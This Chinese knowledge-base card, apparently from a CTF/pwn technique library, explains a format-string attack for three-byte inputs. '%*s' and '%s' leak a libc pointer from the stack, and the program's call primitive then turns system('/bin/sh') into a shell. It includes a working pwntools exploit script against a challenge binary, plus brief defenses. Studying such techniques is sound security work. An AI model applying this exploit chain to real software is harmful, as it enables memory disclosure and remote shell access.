---
id: binary-pwn-format-string-star-width-pad-short-input-stack-leak
title: 极短输入格式化字符串：%*s 动态宽度取自残留参数指针撑大输出，后续 %s 泄栈上 libc 指针完成利用
type: scenario
domain: binary
path: binary/pwn/format-string
technique: format-string-star-width-pad-then-stack-leak
tags:
- pwn
- format-string
- star-width
- stack-leak
- libc-leak
- short-input
- stdio-buffer
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1134
  verified_at: '2026-12-13T08:27:21+08:00'
  notes: 已对照原文与全部0张图片核对：%*s动态宽度取自残留RSI指针经_IO_padn产生0xfff字节填充、随后%s泄_IO_2_1_stdin_指针、libc偏移0x1ec980等价libc.sym_IO_2_1_stdin_、函数指针调用原语传/bin/sh均与原文exp一致；fprintf到/dev/null半链已按规则跳过；无source字段、无比赛名、无affected_versions
url: /docs/binary/pwn/format-string/binary-pwn-format-string-star-width-pad-short-input-stack-leak/
draft: false
kb_aliases:
- '%*s 泄栈'
- 动态宽度泄 libc
- 三字节格式化字符串
- 极短 fmt 输入利用
- star width stack leak
- 宽度字段撑大输出
---

## 一句话结论

当格式化字符串漏洞的每次输入被限制到只有 3 字节、常规 `%p` 找偏移的思路放不下时，可以只发 `%*s`：`*` 的宽度取自调用时残留的可变参数寄存器（常是一个 libc/栈指针，数值巨大），vfprintf 按该宽度经 `_IO_padn` 产生海量填充输出；随后再发一次 `%s`，即可从栈上打印出带 libc 指针的数据（如 `_IO_2_1_stdin_`），泄露 libc 基址，再配合程序自带的任意函数指针调用原语把指针改成 `system` 并传入 `/bin/sh` 即可 getshell。

## 原理

- **可变参数槽位是残留值**：`printf(buf)` 只有格式串一个参数，SysV x86-64 下可变参数从 rsi/rdx/rcx/r8/r9 开始取；调用方没有显式传参时，这些寄存器仍保存着前序调用留下的值（往往是栈或 libc 指针）。`%*s` 的第一个参数是宽度，于是宽度被解释成一个巨大的指针数值（实例中为 `_IO_2_1_stdin_+131`）。
- **宽度字段触发大输出**：vfprintf 对 `%*s` 需要先补齐宽度，内部走 `_IO_padn` 之类的填充路径；宽度是巨大的 libc 地址量级时，输出会按 stdio 缓冲区（约 0x1000）成块刷出 0xfff 字节的填充，既改变了栈/缓冲区状态，也让“只给 3 字节输入”的程序产生远超输入量的输出副作用。
- **紧随的 `%s` 变成栈读取**：第一次巨型填充后，再以 `%s` 调用 printf，`%s` 消费的可变参数槽（残留寄存器）指向栈上区域，该区域内残留着填充空格与 libc 指针（实测尾部为 `_IO_2_1_stdin_` 的 6 字节小端地址），以 NUL 截止打印，正好把 libc 地址带回给攻击者。
- **长度限制下的可行性**：`%*s` 恰好 3 字节、`%s` 仅 2 字节，均能通过 `scanf("%3s")`/固定 4 字节缓冲区；这种“宽度 + 字符串”两发组合绕开了常规需要较长 payload 才能指定的 `%<n>$p` 偏移探测。
- **为何不通用**：泄漏内容依赖目标进程的寄存器/栈残留与 libc 布局，宽度数值可能大到导致输出极慢（文章明确提到类似爆破的时间成本），因此按目标调试后使用，卡内置信度标 medium。

## 触发条件

- 存在 `printf(user_buf)` 一类直接以用户输入为格式串的调用，且支持多次调用。
- 单次输入长度被严格限制（如 3 字节），使常规 `%p`/`%n$p` 偏移 payload 无法构造。
- 进程栈/寄存器中残留有 libc 指针，且后续 `%s` 的参数槽能指向含该指针的栈区域（需按目标调试验证）。
- 程序本身另有可利用的写/调用原语（本例为可输入任意函数指针并以 `/bin/sh` 调用），或能继续叠加格式串写。

## 利用步骤

1. 选择 printf 功能，发送 `%*s`，观察是否出现成块（0xfff 字节）的巨量填充输出，确认宽度取自残留指针。
2. 再次选择 printf，发送 `%s`，接收输出直到 `\x7f` 字节，取末 6 字节还原为 libc 指针（如 `_IO_2_1_stdin_`）。
3. 用已知的 libc 版本计算 `libc_base`（指针 - `_IO_2_1_stdin_` 偏移）。
4. 通过程序的任意调用原语把目标函数指针设为 `libc_base + system`，参数传 `/bin/sh`，获得 shell；或继续用格式串把自由写改为 `system`。

## PoC

```python
from pwn import *
context(arch='amd64', os='linux')

r = process('./chal')
elf = ELF('./chal')

def get_addr():
    return u64(r.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))

r.sendlineafter(b'call', b'1')
r.sendline(b'%*s')          # 3 字节：* 宽度取自残留参数指针，产生巨量填充
r.sendlineafter(b'call', b'1')
r.sendline(b'%s')           # 2 字节：打印栈数据，末尾带 _IO_2_1_stdin_ 指针

libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
libc_base = get_addr() - libc.sym['_IO_2_1_stdin_']

r.sendlineafter(b'call', b'2')
r.sendline(str(hex(libc_base + libc.sym['system'])).encode())
r.interactive()
```

## 变体与关联

- `%*d` 同样从可变参数取宽度，区别在输出内容是十进制数字，填充量与 `%*s` 一致；库内 `vsnprintf` 无回显场景用 `%*d` 把宽度值转化为 `%n` 计数，与本卡的“宽度泄栈”是同一原语的不同去向。
- 若目标用 `fprintf(fp, buf)` 且 `fp` 指向 `/dev/null`，输出不可见但格式串解析依旧，思路需改为 `%n` 计数写（文章只给出思路未完成利用）。
- 与常规 `%p` 偏移探测互补：长度不受限时优先常规方法；长度受限到 3 字节时才值得尝试本手法。

## 检测与防御

- 禁止把用户输入直接作为 printf 系列函数格式串之外，还要对 `%*` 动态宽度做长度/数值上限约束。
- 编译期开启 `-Wformat-security`、`-D_FORTIFY_SOURCE`，对非字面量格式串告警。
- 运行时监控输出量异常膨胀（远大于输入）以及随后的崩溃/敏感内存泄露。

## 参考手法

- 无
